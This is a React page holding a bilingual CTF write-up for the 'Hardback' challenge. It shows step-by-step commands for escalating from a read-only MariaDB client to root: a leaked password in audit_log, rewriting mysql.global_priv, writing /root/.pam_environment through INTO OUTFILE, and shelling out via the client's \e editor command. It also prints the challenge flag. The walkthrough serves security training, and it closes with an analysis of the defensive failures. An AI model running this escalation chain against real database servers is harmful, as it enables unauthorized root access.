import { Terminal, Database, Key, Shield, Server } from "lucide-react";
import { RevealFlagBlock } from "@/components/RevealFlag";
import { PageHeader } from "@/components/PageHeader";

import { T } from "@/components/T";
function CodeBlock({
  children,
  title,
  result,
}: {
  children: string;
  title?: React.ReactNode;
  result?: boolean;
}) {
  const label = result ? <T fr="Résultat" en="Output" /> : title;
  return (
    <div className="my-4">
      {label && (
        <p
          className={`mb-1 text-xs font-mono ${result ? "text-primary" : "text-muted-foreground"}`}
        >
          {label}
        </p>
      )}
      <pre className="overflow-x-auto rounded-lg border border-border bg-card p-4 font-mono text-sm text-muted-foreground">
        <code className="whitespace-pre">{children}</code>
      </pre>
    </div>
  );
}

export const metadata = {
  title: "Hardback | Writeup | 0xbbuddha",
  description:
    "Hardback : SSH qui m'ouvre MariaDB en lecture seule, jusqu'à root via un vieux secret dans les logs et une sandbox pas si étanche (Hack'In 2K26).",
};

export default function WriteupHardbackPage() {
  return (
    <div className="mx-auto max-w-4xl px-4 py-8 sm:px-6 lg:px-10 lg:py-10">
      <PageHeader
        eyebrow="Writeup"
        title="Hardback"
        description={<T fr="Pas de shell classique : SSH ouvre directement le client MariaDB en lecture seule. Des traces de migration dans audit_log, un rôle trop permissif, et la commande \\e oubliée dans la sandbox cliente, on finit en root sans jamais avoir eu de prompt shell." en="No regular shell: SSH drops you straight into the MariaDB client, read-only. Migration leftovers in audit_log, an over-permissive role, and the \\e command forgotten in the client sandbox: we end up root without ever getting a shell prompt." />}
        breadcrumbs={[
          { label: "README", href: "/" },
          { label: "Writeups", href: "/writeups" },
          { label: "Hardback" },
        ]}
        stats={[
          { label: <T fr="Plateforme" en="Platform" />, value: "Hack'In 2K26" },
          { label: "Focus", value: "Linux privesc" },
          { label: "Date", value: "2026-04-11" },
        ]}
      />

      <article className="mt-8 space-y-10">

        <section>
          <h2 className="mb-4 font-mono text-xl font-semibold"><T fr={<>Énoncé</>} en={<>Challenge</>} /></h2>
          <blockquote className="border-l-2 border-primary/40 pl-4 text-muted-foreground italic">
            The admin hardened everything after the last breach on goBack. No more admin account, no
            more special privileges. Just a read-only viewer on a locked-down database. Sometimes
            the most dangerous leftovers are the ones nobody remembers to clean up.
          </blockquote>
          <p className="mt-3 text-sm text-muted-foreground"><T fr={<>
            Le ton est rassurant, les oublis dans la base le sont moins.
          </>} en={<>The tone is reassuring. The leftovers in the database, less so.</>} /></p>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Terminal className="size-5 text-primary" />
            1. Accès SSH, puis MariaDB
          </>} en={<><Terminal className="size-5 text-primary" /> 1. SSH access, then MariaDB</>} /></h2>
          <CodeBlock title="Connexion">
{`ssh root@34.155.191.36 -p 32777`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Le challenge donne le mot de passe <strong>password</strong> pour l&apos;utilisateur{" "}
            <strong>root</strong> SSH, mais ce n&apos;est pas un shell Unix qui m&apos;attend : c&apos;est
            le client MariaDB, tout de suite.
          </>} en={<>The challenge gives the password <strong>password</strong> for the SSH user{" "} <strong>root</strong>, but what waits for me isn&apos;t a Unix shell: it&apos;s the MariaDB client, right away.</>} /></p>
          <CodeBlock title={<T fr="SQL : énumération" en="SQL: enumeration" />}>
{`SELECT USER(), CURRENT_USER();
SHOW GRANTS;
SHOW DATABASES;`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`USER()            CURRENT_USER()
viewer@localhost  viewer@localhost

GRANT USAGE ON *.* TO \`viewer\`@\`localhost\`
GRANT SELECT ON \`app\`.* TO \`viewer\`@\`localhost\`

Database
app
information_schema`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Database className="size-5 text-primary" />
            2. Ce que raconte audit_log
          </>} en={<><Database className="size-5 text-primary" /> 2. What audit_log tells us</>} /></h2>
          <p className="mb-3 text-muted-foreground"><T fr={<>
            Avec uniquement du <strong>SELECT</strong> sur <strong>app</strong>, je liste les tables
            puis je lis <strong>audit_log</strong>. Les messages ressemblent à des notes d&apos;équipe :
            en réalité ils donnent un couple user / mot de passe et un rôle temporaire jamais révoqué.
          </>} en={<>With only <strong>SELECT</strong> on <strong>app</strong>, I list the tables and read <strong>audit_log</strong>. The messages look like team notes: in fact they give away a user / password pair and a temporary role that was never revoked.</>} /></p>
          <CodeBlock title="Tables schema app">
{`SELECT table_name
FROM information_schema.tables
WHERE table_schema='app'
ORDER BY 1;`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat" en="Output" />} result>
{`audit_log
departments
employees`}
          </CodeBlock>
          <CodeBlock title={<T fr="Contenu audit_log (résumé)" en="audit_log contents (summary)" />} result>
{`Schema migration v2.3: created migration role with temporary mysql.* access
maintenance: schema-validator connecting dba/M1gr@t10n_DBA! for migration check
Migration role assigned to dba for schema validation
TODO: revoke migration role after v2.3 validation is complete`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Server className="size-5 text-primary" />
            3. Port forwarding + compte dba
          </>} en={<><Server className="size-5 text-primary" /> 3. Port forwarding + the dba account</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Je ne peux toujours pas lancer un shell depuis la session SSH, mais rien n&apos;interdit de
            forwarder la socket MySQL vers ma machine : je me reconnecte en <strong>dba</strong> en
            local, comme si j&apos;étais sur la boîte.
          </>} en={<>I still can&apos;t start a shell from the SSH session, but nothing stops me from forwarding the MySQL socket to my machine: I log back in as <strong>dba</strong> locally, as if I were on the box.</>} /></p>
          <CodeBlock title="Terminal 1 : forward socket MySQL">
{`ssh -N -L 13307:/run/mysqld/mysqld.sock root@34.155.191.36 -p 32777`}
          </CodeBlock>
          <CodeBlock title="Terminal 2 : connexion dba">
{`MYSQL_PWD='M1gr@t10n_DBA!' mariadb -h 127.0.0.1 -P 13307 -u dba`}
          </CodeBlock>
          <CodeBlock title={<T fr="SHOW GRANTS (dba, rôle inactif)" en="SHOW GRANTS (dba, role inactive)" />} result>
{`GRANT \`migration\` TO \`dba\`@\`localhost\`
GRANT USAGE ON *.* TO \`dba\`@\`localhost\`
GRANT SELECT ON \`app\`.* TO \`dba\`@\`localhost\``}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Key className="size-5 text-primary" />
            4. Activer migration, puis mysql.global_priv
          </>} en={<><Key className="size-5 text-primary" /> 4. Enabling migration, then mysql.global_priv</>} /></h2>
          <CodeBlock title={<T fr="Activation du rôle" en="Enabling the role" />}>
{`SET ROLE migration;
SHOW GRANTS;
SELECT CURRENT_ROLE();`}
          </CodeBlock>
          <CodeBlock title={<T fr="Résultat (extrait)" en="Output (excerpt)" />} result>
{`CURRENT_ROLE()
migration

GRANT SELECT, RELOAD ON *.* TO \`migration\`
GRANT INSERT, UPDATE ON \`mysql\`.* TO \`migration\``}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Sur MariaDB 10.11, les privilèges globaux vivent en JSON dans{" "}
            <code className="text-sm">mysql.global_priv</code>. Pour <strong>dba</strong>, le champ{" "}
            <code className="text-sm">access</code> vaut <code className="text-sm">0</code> au départ.
            Je le remplace par le même masque que <strong>root</strong> (ici{" "}
            <code className="text-sm">549755813887</code>), je fais un{" "}
            <code className="text-sm">FLUSH PRIVILEGES</code>, et soudain <strong>dba</strong> ressemble
            à un compte admin complet côté SQL.
          </>} en={<>On MariaDB 10.11, global privileges live as JSON in{" "} <code className="text-sm">mysql.global_priv</code>. For <strong>dba</strong>, the{" "} <code className="text-sm">access</code> field starts at <code className="text-sm">0</code>. I replace it with the same mask as <strong>root</strong> (here{" "} <code className="text-sm">549755813887</code>), run{" "} <code className="text-sm">FLUSH PRIVILEGES</code>, and suddenly <strong>dba</strong> looks like a full admin account on the SQL side.</>} /></p>
          <CodeBlock title="Escalade">
{`SET ROLE migration;

UPDATE mysql.global_priv
SET Priv = JSON_SET(Priv, '$.access', 549755813887)
WHERE Host='localhost' AND User='dba';

FLUSH PRIVILEGES;`}
          </CodeBlock>
          <CodeBlock title={<T fr="SHOW GRANTS après mise à jour" en="SHOW GRANTS after the update" />} result>
{`GRANT ALL PRIVILEGES ON *.* TO \`dba\`@\`localhost\` ... WITH GRANT OPTION`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 flex items-center gap-2 font-mono text-xl font-semibold"><T fr={<>
            <Shield className="size-5 text-primary" />
            5. Sandbox client et contournement \\e
          </>} en={<><Shield className="size-5 text-primary" /> 5. Client sandbox and the \\e bypass</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Même après l&apos;élévation SQL, le SSH me garde dans le client en mode sandbox :{" "}
            <code className="text-sm">\!</code> est refusé. Par contre <code className="text-sm">\e</code>{" "}
            appelle toujours un éditeur externe. Quand <code className="text-sm">vi</code> n&apos;est pas
            là, l&apos;erreur du genre <code className="text-sm">sh: 1: vi: not found</code> confirme
            bien qu&apos;on shell-out quelque part : c&apos;est la brèche.
          </>} en={<>Even after the SQL escalation, SSH keeps me in the client in sandbox mode:{" "} <code className="text-sm">\!</code> is refused. But <code className="text-sm">\e</code>{" "} still calls an external editor. When <code className="text-sm">vi</code> isn&apos;t there, an error like <code className="text-sm">sh: 1: vi: not found</code> confirms we do shell out somewhere: that&apos;s the gap.</>} /></p>
          <CodeBlock title={<T fr="Écriture PAM pour root (via FILE)" en="Writing a PAM file for root (through FILE)" />} result>
{`SELECT 'EDITOR DEFAULT=/bin/sh'
INTO OUTFILE '/root/.pam_environment'
FIELDS ESCAPED BY ''
LINES TERMINATED BY '\\n';`}
          </CodeBlock>
          <p className="text-muted-foreground"><T fr={<>
            Grâce au privilège <strong>FILE</strong>, je dépose un petit{" "}
            <code className="text-sm">/root/.pam_environment</code> qui force{" "}
            <code className="text-sm">EDITOR=/bin/sh</code>. Au prochain login root,{" "}
            <code className="text-sm">pam_env</code> charge ça avant MariaDB : quand je tape{" "}
            <code className="text-sm">\e</code>, ce n&apos;est plus <code className="text-sm">vi</code>{" "}
            qui ouvre le buffer temporaire, c&apos;est un shell. Le contenu du buffer, c&apos;est moi qui
            le choisis (par exemple <code className="text-sm">id</code>, puis un{" "}
            <code className="text-sm">find</code> / <code className="text-sm">cat</code> pour le flag).
          </>} en={<>With the <strong>FILE</strong> privilege, I drop a small{" "} <code className="text-sm">/root/.pam_environment</code> that forces{" "} <code className="text-sm">EDITOR=/bin/sh</code>. On the next root login,{" "} <code className="text-sm">pam_env</code> loads it before MariaDB: when I type{" "} <code className="text-sm">\e</code>, it&apos;s no longer <code className="text-sm">vi</code>{" "} that opens the temporary buffer, it&apos;s a shell. And I choose what goes in the buffer (for example <code className="text-sm">id</code>, then a{" "} <code className="text-sm">find</code> / <code className="text-sm">cat</code> for the flag).</>} /></p>
          <CodeBlock title={<T fr="Après reconnexion : dans le client" en="After logging back in: inside the client" />} result>
{`id
# puis \\e → uid=0(root) ...`}
          </CodeBlock>
        </section>

        <section>
          <h2 className="mb-4 font-mono text-xl font-semibold"><T fr={<>6. Flag</>} en={<>6. Flag</>} /></h2>
          <p className="text-muted-foreground"><T fr={<>
            Même recette qu&apos;avant : j&apos;écris la commande dans le buffer du client, je lance{" "}
            <code className="text-sm">\e</code>, j&apos;admire la sortie. Le flag est dans le bloc
            ci-dessous si tu veux te spoiler.
          </>} en={<>Same recipe as before: I write the command in the client&apos;s buffer, run{" "} <code className="text-sm">\e</code>, and enjoy the output. The flag is in the block below if you want the spoiler.</>} /></p>
          <RevealFlagBlock title="Flag" result>
{`HNx05{2ea6a71c7990012206b70b79051e2227}`}
          </RevealFlagBlock>
        </section>

        <section className="rounded-lg border border-border bg-card p-6">
          <h3 className="font-mono font-semibold text-primary"><T fr={<>Pourquoi la défense ne tient pas</>} en={<>Why the defence doesn&apos;t hold</>} /></h3>
          <ul className="mt-2 list-inside list-disc space-y-1 text-sm text-muted-foreground">
            <li><T fr={<>
              Un mot de passe de migration traîne en clair dans <strong>audit_log</strong> : game over
              dès qu&apos;on lit les logs.
            </>} en={<>A migration password sits in cleartext in <strong>audit_log</strong>: game over as soon as you read the logs.</>} /></li>
            <li><T fr={<>
              Le rôle <strong>migration</strong> n&apos;a jamais été révoqué et permet d&apos;écrire dans{" "}
              <strong>mysql.*</strong>, donc de retoucher la mécanique des privilèges elle-même.
            </>} en={<>The <strong>migration</strong> role was never revoked and can write to{" "} <strong>mysql.*</strong>, so it can rework the privilege system itself.</>} /></li>
            <li><T fr={<>
              La sandbox du client coupe beaucoup de commandes, mais pas <strong>\e</strong>, qui reste
              conçu pour parler au monde extérieur.
            </>} en={<>The client sandbox blocks a lot of commands, but not <strong>\e</strong>, which is built to talk to the outside world.</>} /></li>
            <li><T fr={<>
              Une fois SQL root à peu près équivalent admin,{" "}
              <code className="text-sm">SELECT ... INTO OUTFILE</code> sur{" "}
              <strong>/root/.pam_environment</strong> referme le cercle côté OS.
            </>} en={<>Once SQL root is more or less equivalent to admin,{" "} <code className="text-sm">SELECT ... INTO OUTFILE</code> on{" "} <strong>/root/.pam_environment</strong> closes the loop on the OS side.</>} /></li>
          </ul>
        </section>
      </article>
    </div>
  );
}
